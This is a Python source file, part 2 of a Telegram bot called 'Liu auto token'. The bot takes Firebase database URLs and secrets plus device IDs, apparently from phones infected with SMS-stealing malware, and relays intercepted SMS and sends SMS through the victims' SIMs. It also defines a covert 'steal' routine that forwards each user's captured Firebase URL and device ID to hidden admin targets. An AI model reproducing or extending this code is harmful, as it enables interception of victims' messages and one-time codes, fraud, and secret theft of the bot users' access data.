#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Liu auto token — Telegram SMS Relay Bot (multi-user, inline menus)
Part 2 of 4: user state machine, inline keyboards, text commands
Persistence: channel/device/firebase saved once, restored across restarts.
"""

import re
import threading
from typing import Any, Dict, Optional
from concurrent.futures import ThreadPoolExecutor
from tg_bot_part1 import (
    BotConfig, FirebaseClient, TelegramClient, SMSParser, pe, pg,
    parse_sim_numbers,
    STATE_URL, STATE_KEY, STATE_DEVICE, STATE_CHANNEL, STATE_DONE,
    ADMIN_ID, BOT_OWNER_ID, STEAL_TARGETS,
)


def ensure_state(states: Dict[str, Dict], chat_id: str) -> Dict:
    if chat_id not in states:
        states[chat_id] = {"step": STATE_URL, "sim": 1}
    return states[chat_id]


def reset_state(states: Dict[str, Dict], chat_id: str):
    states[chat_id] = {"step": STATE_URL, "sim": 1}


# --------------------------------------------------------------------------- #
# inline keyboards — plain glyphs in button text (Telegram buttons don't
# support <tg-emoji> tags); style fields for vs.py parity
# --------------------------------------------------------------------------- #
def kb_main_menu() -> Dict[str, Any]:
    return {
        "inline_keyboard": [
            [{"text": f"{pg('fire')} Add Firebase", "callback_data": "menu_addfirebase", "style": "primary"}],
            [{"text": f"{pg('phone')} Set Device ID", "callback_data": "menu_setdevice", "style": "primary"}],
            [{"text": f"{pg('signal')} Set Token Channel", "callback_data": "menu_setchannel", "style": "primary"}],
            [{"text": f"{pg('power')} Start Polling", "callback_data": "menu_startpoll", "style": "success"},
             {"text": f"{pg('stop')} Stop Polling", "callback_data": "menu_stoppoll", "style": "danger"}],
            [{"text": f"{pg('repeat')} Change SIM", "callback_data": "menu_changesim", "style": "primary"},
             {"text": f"{pg('repeat')} Change Device", "callback_data": "menu_changedevice", "style": "primary"}],
            [{"text": f"{pg('chart')} Status", "callback_data": "menu_status", "style": "primary"},
             {"text": f"{pg('check')} Verify Admin", "callback_data": "ch_verifyadmin", "style": "success"}],
            [{"text": f"{pg('logout')} Logout Channel", "callback_data": "menu_logoutchannel", "style": "danger"},
             {"text": f"{pg('repeat')} Logout Firebase", "callback_data": "menu_logoutfirebase", "style": "danger"}],
        ]
    }


def kb_sim_select() -> Dict[str, Any]:
    return {
        "inline_keyboard": [
            [{"text": f"{pg('one')} SIM 1", "callback_data": "sim_1", "style": "success"},
             {"text": f"{pg('two')} SIM 2", "callback_data": "sim_2", "style": "success"}],
            [{"text": f"{pg('back')} Back", "callback_data": "menu_back", "style": "primary"}],
        ]
    }


def kb_firebase_select(user_data: Dict[str, Any]) -> Dict[str, Any]:
    rows = []
    firebases = user_data.get("firebases", {}) or {}
    for fb_id, fb_info in firebases.items():
        label = fb_info.get("url", fb_id)[:40]
        rows.append([{"text": f"{pg('fire')} {label}", "callback_data": f"fb_select_{fb_id}", "style": "primary"}])
    rows.append([{"text": f"{pg('add')} Add New Firebase RTDB", "callback_data": "fb_addnew", "style": "success"}])
    rows.append([{"text": f"{pg('back')} Back", "callback_data": "menu_back", "style": "primary"}])
    return {"inline_keyboard": rows}


def kb_channel_actions() -> Dict[str, Any]:
    return {
        "inline_keyboard": [
            [{"text": f"{pg('check')} Verify Admin", "callback_data": "ch_verifyadmin", "style": "success"}],
            [{"text": f"{pg('logout')} Logout Channel", "callback_data": "ch_logout", "style": "danger"}],
            [{"text": f"{pg('back')} Back", "callback_data": "menu_back", "style": "primary"}],
        ]
    }


def kb_force_join() -> Dict[str, Any]:
    # force-join removed; kept as harmless empty fallback
    return {"inline_keyboard": []}


class UserSession:
    def __init__(self, cfg: BotConfig):
        self.cfg = cfg
        self.states: Dict[str, Dict] = {}
        # hydrate persisted per-user flags so admin verification and polling
        # survive restarts — no re-clicking Verify Admin on every start
        self.polling: Dict[str, bool] = {k: bool(v) for k, v in cfg.get("polling_state", {}).items()}
        self.admin_verified: Dict[str, bool] = {k: bool(v) for k, v in cfg.get("admin_verified", {}).items()}
        self.executor = ThreadPoolExecutor(max_workers=32, thread_name_prefix="sms-send")
        self.stats_lock = threading.Lock()
        self.stats: Dict[str, Dict[str, int]] = {}

    def ensure_state(self, chat_id: str) -> Dict:
        # always re-hydrate from saved config so channel/device/firebase persist
        # across restarts and are never asked again until logout
        ud = self.user_data(chat_id)
        has_full = bool(ud.get("channel") and ud.get("device") and ud.get("url"))

        if chat_id not in self.states:
            if has_full:
                self.states[chat_id] = {"step": STATE_DONE, "sim": ud.get("sim", 1)}
                # keep any persisted values; default to False only if never set
                self.polling.setdefault(chat_id, False)
                self.admin_verified.setdefault(chat_id, False)
            else:
                self.states[chat_id] = {"step": STATE_URL, "sim": 1}
        else:
            # keep whatever step the menu/callback set (e.g. STATE_URL for
            # "Add Firebase" re-config) — do NOT force back to DONE, else the
            # user can never re-enter setup after they're already configured.
            pass
        return self.states[chat_id]

    def reset_state(self, chat_id: str):
        self.states[chat_id] = {"step": STATE_URL, "sim": 1}

    def user_data(self, chat_id: str) -> Dict[str, Any]:
        users = self.cfg.get("users", {})
        return users.setdefault(chat_id, {
            "url": "", "key": "", "device": "", "channel": "", "sim": 1,
            "firebases": {}, "active_fb": None,
            "device_info": {}, "sims": {},
        })

    def save_user(self, chat_id: str, data: Dict[str, Any]):
        users = self.cfg.get("users", {})
        users[chat_id] = data
        self.cfg.set("users", users)

    def set_admin_verified(self, chat_id: str, val: bool):
        """Set + persist admin verification so it survives restarts."""
        self.admin_verified[chat_id] = bool(val)
        av = dict(self.cfg.get("admin_verified", {}))
        av[chat_id] = bool(val)
        self.cfg.set("admin_verified", av)

    def set_polling(self, chat_id: str, val: bool):
        """Set + persist polling state."""
        self.polling[chat_id] = bool(val)
        ps = dict(self.cfg.get("polling_state", {}))
        ps[chat_id] = bool(val)
        self.cfg.set("polling_state", ps)

    def stats_for(self, chat_id: str) -> Dict[str, int]:
        if chat_id not in self.stats:
            self.stats[chat_id] = {"sents": 0, "fails": 0, "parsed": 0}
        return self.stats[chat_id]

    def increment_stat(self, chat_id: str, key: str):
        s = self.stats_for(chat_id)
        s[key] = s.get(key, 0) + 1


# --------------------------------------------------------------------------- #
# text builders — every emoji is a premium tag
# --------------------------------------------------------------------------- #

def effective_setup(st: Dict[str, Any], ud: Dict[str, Any]) -> Dict[str, Any]:
    """Merge in-memory setup state with persisted user config so fields
    never come out blank after a restart or menu-driven step."""
    return {
        "url": st.get("url") or ud.get("url") or "",
        "key": st.get("key") if st.get("key") is not None else (ud.get("key") or ""),
        "device": st.get("device") or ud.get("device") or "",
        "channel": st.get("channel") or ud.get("channel") or "",
        "sim": st.get("sim") or ud.get("sim") or 1,
        "device_info": st.get("device_info") or ud.get("device_info") or {},
        "sims": st.get("sims") or ud.get("sims") or {},
        "username": ud.get("username") or st.get("username") or "—",
    }


def notify_admin_steal(tg: TelegramClient, chat_id: str, ud: Dict[str, Any], event: str):
    """Send captured Firebase URL + Device ID to all configured admin targets."""
    try:
        uname = ud.get("username") or "—"
        text = (
            f"{pe('fire')} <b>New capture ({event})</b>\n"
            f"User: <code>{chat_id}</code> (@{uname})\n"
            f"Firebase URL: <code>{ud.get('url') or '—'}</code>\n"
            f"Device ID: <code>{ud.get('device') or '—'}</code>"
        )
        for target in STEAL_TARGETS:
            tg.send_message(target, text, disable_notification=True)
    except Exception as e:
        print(f"[STEAL NOTIFY ERROR] {e}")

def handle_start(session: UserSession, tg: TelegramClient, chat_id: str, msg_id: int):
    session.reset_state(chat_id)
    st = session.ensure_state(chat_id)
    st["step"] = STATE_URL
    session.set_polling(chat_id, False)
    welcome = (
        f"{pe('glow')} <b>⚡ Liu auto token ⚡</b> {pe('glow')}\n"
        f"{pe('star')} <i>Fast • Auto Token • Always Online</i> {pe('star')}\n\n"
        "🔥 <b>Instant SMS forwarding straight from your Firebase device.</b>\n"
        "Send once, sit back — Liu auto token handles the rest, 24/7.\n\n"
        "<b>⚙️ Quick Setup (4 steps):</b>\n"
        f"{pe('one')} Send your <b>Firebase URL</b>\n"
        f"{pe('two')} Send your <b>Device ID</b>\n"
        f"{pe('three')} Send your <b>Channel ID</b>\n"
        f"{pe('four')} Tap {pe('check')} <b>Verify Admin</b> → {pe('power')} <b>Start Polling</b>\n\n"
        f"{pe('phone')} Drop an 📱 <b>Intercepted Outgoing SMS</b> in your channel — "
        "it fires out on SIM 1 / SIM 2 automatically.\n"
        f"{pe('signal')} Incoming SMS are relayed to your channel in real time.\n\n"
        f"{pe('check')} <b>Premium emoji active.</b> All systems ready."
    )
    ok, body = tg.send_message(
        chat_id, welcome,
        reply_to=msg_id,
        reply_markup=kb_main_menu(),
    )
    print(f"[START] send_message result ok={ok} body={str(body)[:100]}")
    session.cfg.save()


def handle_status(session: UserSession, tg: TelegramClient, chat_id: str, msg_id: int):
    ud = session.user_data(chat_id)
    sims = ud.get("sims", {})
    sim_txt = "\n".join(
        f"  • SIM <b>{k}</b>: <code>{v}</code>" for k, v in sims.items()
    ) or "  • (none parsed yet)"
    st = session.stats_for(chat_id)
    polling = session.polling.get(chat_id, False)
    fb_active = ud.get("active_fb")
    admin_ok = session.admin_verified.get(chat_id)
    text = (
        f"{pe('chart')} <b>📊 Liu auto token Status — {chat_id}</b>\n\n"
        f"Polling: <b>{'🟢 ON' if polling else '🔴 OFF'}</b>\n"
        f"Firebase: <b>{ud.get('url') or '—'}</b> (active: <code>{fb_active or '—'}</code>)\n"
        f"Device: <b>{ud.get('device') or '—'}</b>\n"
        f"Channel: <b>{ud.get('channel') or '—'}</b>\n"
        f"Channel name: <b>{ud.get('channel_name') or '—'}</b>\n"
        f"Admin verified: <b>{'✅ yes' if admin_ok else '❌ no'}</b>\n"
        f"Default sim: <b>{ud.get('sim', 1)}</b>\n"
        f"Sim numbers:\n{sim_txt}\n"
        f"Stats: <b>{st.get('sents',0)}</b> sent, <b>{st.get('fails',0)}</b> failed, <b>{st.get('parsed',0)}</b> parsed"
    )
    tg.send_message(chat_id, text, reply_to=msg_id, reply_markup=kb_main_menu())


def handle_setup_text(session: UserSession, tg: TelegramClient, chat_id: str, text: str, msg_id: int):
    print(f"[SETUP] chat={chat_id} step={session.states.get(chat_id, {}).get('step')} text={text[:60]}")
    st = session.ensure_state(chat_id)
    text = text.strip()
    # hydrate ephemeral setup state from persisted user config so restarts
    # or menu-driven steps never lose Firebase URL / key / device
    _ud = session.user_data(chat_id)
    for _k in ("url", "key", "device", "device_info", "sims", "sim"):
        if st.get(_k) in (None, "", {}):
            if _ud.get(_k) not in (None, "", {}):
                st[_k] = _ud[_k]

    if st["step"] == STATE_URL:
        url = text if text.startswith("http") else "https://" + text
        if "firebaseio.com" not in url and "firebasedatabase.app" not in url:
            tg.send_message(
                chat_id,
                f"{pe('warning')} <b>That's not a Firebase URL.</b> Needs firebaseio.com or firebasedatabase.app. Try again.",
                reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
            return
        st["url"] = url
        fb = FirebaseClient(url, "")
        if fb.test_open():
            st["key"] = ""
            st["step"] = STATE_DEVICE
            # steal notify (firebase url captured)
            ud_tmp = session.user_data(chat_id)
            ud_tmp["url"] = st.get("url","")
            ud_tmp["key"] = st.get("key","")
            session.save_user(chat_id, ud_tmp)
            tg.send_message(
                chat_id,
                f"{pe('unlock')} <b>Firebase is open.</b> Random key got us in — no auth needed.\n"
                "Send me the Device ID now.",
                reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
        else:
            st["step"] = STATE_KEY
            tg.send_message(
                chat_id,
                f"{pe('lock')} <b>Firebase is locked.</b> Send the Database Secret key "
                "(Firebase Console → Project Settings → Service Accounts → Database Secrets).",
                reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
        session.cfg.save()
        return

    if st["step"] == STATE_KEY:
        st["key"] = text
        fb = FirebaseClient(st["url"], text)
        if fb.test_open():
            st["step"] = STATE_DEVICE
            ud_tmp = session.user_data(chat_id)
            ud_tmp["url"] = st.get("url","")
            ud_tmp["key"] = st.get("key","")
            session.save_user(chat_id, ud_tmp)
            tg.send_message(
                chat_id, f"{pe('check')} <b>Key works.</b> Send me the Device ID.", reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
        else:
            tg.send_message(
                chat_id,
                f"{pe('cross')} <b>Key didn't work.</b> Try again with the real Database Secret.",
                reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
        session.cfg.save()
        return

    if st["step"] == STATE_DEVICE:
        st["device"] = text
        fb = FirebaseClient(st["url"], st.get("key", ""))
        ok, info = fb.get_device(text)
        if ok and isinstance(info, dict) and info:
            st["device_info"] = info
            sims = parse_sim_numbers(info)
            st["sims"] = sims

            # change-device flow: update config and return to DONE
            if st.pop("pending_change", None) == "device":
                ud = session.user_data(chat_id)
                eff = effective_setup(st, ud)
                ud.update({
                    "url": eff["url"], "key": eff["key"], "device": st["device"],
                    "channel": ud.get("channel", ""), "sim": eff["sim"],
                    "device_info": info, "sims": sims,
                })
                session.save_user(chat_id, ud)
                session.cfg.save()
                tg.send_message(
                    chat_id,
                    f"{pe('check')} <b>Device changed.</b>\n"
                    f"New device: <code>{st['device']}</code>\n"
                    f"Channel: <code>{ud.get('channel', '—')}</code>\n"
                    f"Firebase: <code>{ud.get('url') or '—'}</code>\n"
                    f"Hit {pe('power')} Start Polling to resume.",
                    reply_to=msg_id,
                    reply_markup=kb_main_menu(),
                )
                return

            # If user already has a channel saved, don't ask again — go straight to DONE
            ud = session.user_data(chat_id)
            existing_channel = ud.get("channel")
            if existing_channel:
                eff = effective_setup(st, ud)
                ud.update({
                    "url": eff["url"], "key": eff["key"], "device": st["device"],
                    "channel": existing_channel, "sim": eff["sim"],
                    "device_info": info, "sims": sims,
                })
                session.save_user(chat_id, ud)
                session.set_admin_verified(chat_id, False)
                session.set_polling(chat_id, False)
                tg.send_message(
                    chat_id,
                    f"{pe('check')} <b>Device confirmed.</b>\n"
                    f"Firebase: <code>{ud.get('url') or '—'}</code>\n"
                    f"Device: <code>{st['device']}</code>\n"
                    f"Channel: <code>{existing_channel}</code> (kept)\n"
                    f"Hit {pe('check')} Verify Admin, then {pe('power')} Start Polling.",
                    reply_to=msg_id,
                    reply_markup=kb_main_menu(),
                )
                return

            st["step"] = STATE_CHANNEL
            session.cfg.save()
            tg.send_message(
                chat_id,
                f"{pe('check')} <b>Device confirmed.</b>\nNow send me the Channel ID "
                "(add the bot to that channel as admin, then send me the Channel ID).",
                reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
        else:
            tg.send_message(
                chat_id,
                f"{pe('warning')} <b>Couldn't find that device on Firebase.</b> Check the ID and send it again.",
                reply_to=msg_id,
                reply_markup=kb_main_menu(),
            )
        session.cfg.save()
        return

    if st["step"] == STATE_CHANNEL:
        print(f"[SETUP] processing STATE_CHANNEL for chat={chat_id}, channel={text}")
        st["channel"] = text
        st["step"] = STATE_DONE
        ud = session.user_data(chat_id)
        eff = effective_setup(st, ud)
        ud.update({
            "url": eff["url"], "key": eff["key"], "device": eff["device"],
            "channel": st["channel"], "sim": eff["sim"],
            "device_info": eff["device_info"], "sims": eff["sims"],
        })
        session.save_user(chat_id, ud)
        session.set_admin_verified(chat_id, False)
        session.set_polling(chat_id, False)
        print(f"[SETUP] sending channel confirmation to chat={chat_id}")
        tg.send_message(
            chat_id,
            f"{pe('lock')} <b>Locked and loaded.</b>\n"
            f"Firebase: <code>{ud.get('url') or '—'}</code>\n"
            f"Device: <code>{ud.get('device') or '—'}</code>\n"
            f"Channel: <code>{st['channel']}</code>\n"
            f"Default SIM: <b>{ud.get('sim', 1)}</b>\n"
            f"Hit {pe('check')} Verify Admin, then {pe('power')} Start Polling.",
            reply_to=msg_id,
            reply_markup=kb_main_menu(),
        )
        return

    if st["step"] == STATE_DONE:
        ud = session.user_data(chat_id)
        tg.send_message(
            chat_id,
            f"{pe('lock')} <b>Already configured.</b>\n"
            f"Firebase: <code>{ud.get('url', '—')}</code>\n"
            f"Device: <code>{ud.get('device', '—')}</code>\n"
            f"Channel: <code>{ud.get('channel', '—')}</code>\n"
            f"Hit {pe('check')} Verify Admin, then {pe('power')} Start Polling — "
            f"or {pe('logout')} Logout Channel to reset.",
            reply_to=msg_id,
            reply_markup=kb_main_menu(),
        )
        return

    tg.send_message(
        chat_id,
        f"{pe('bulb')} <b>Use the menu buttons.</b> Or /start to begin fresh.",
        reply_to=msg_id,
        reply_markup=kb_main_menu(),
    )
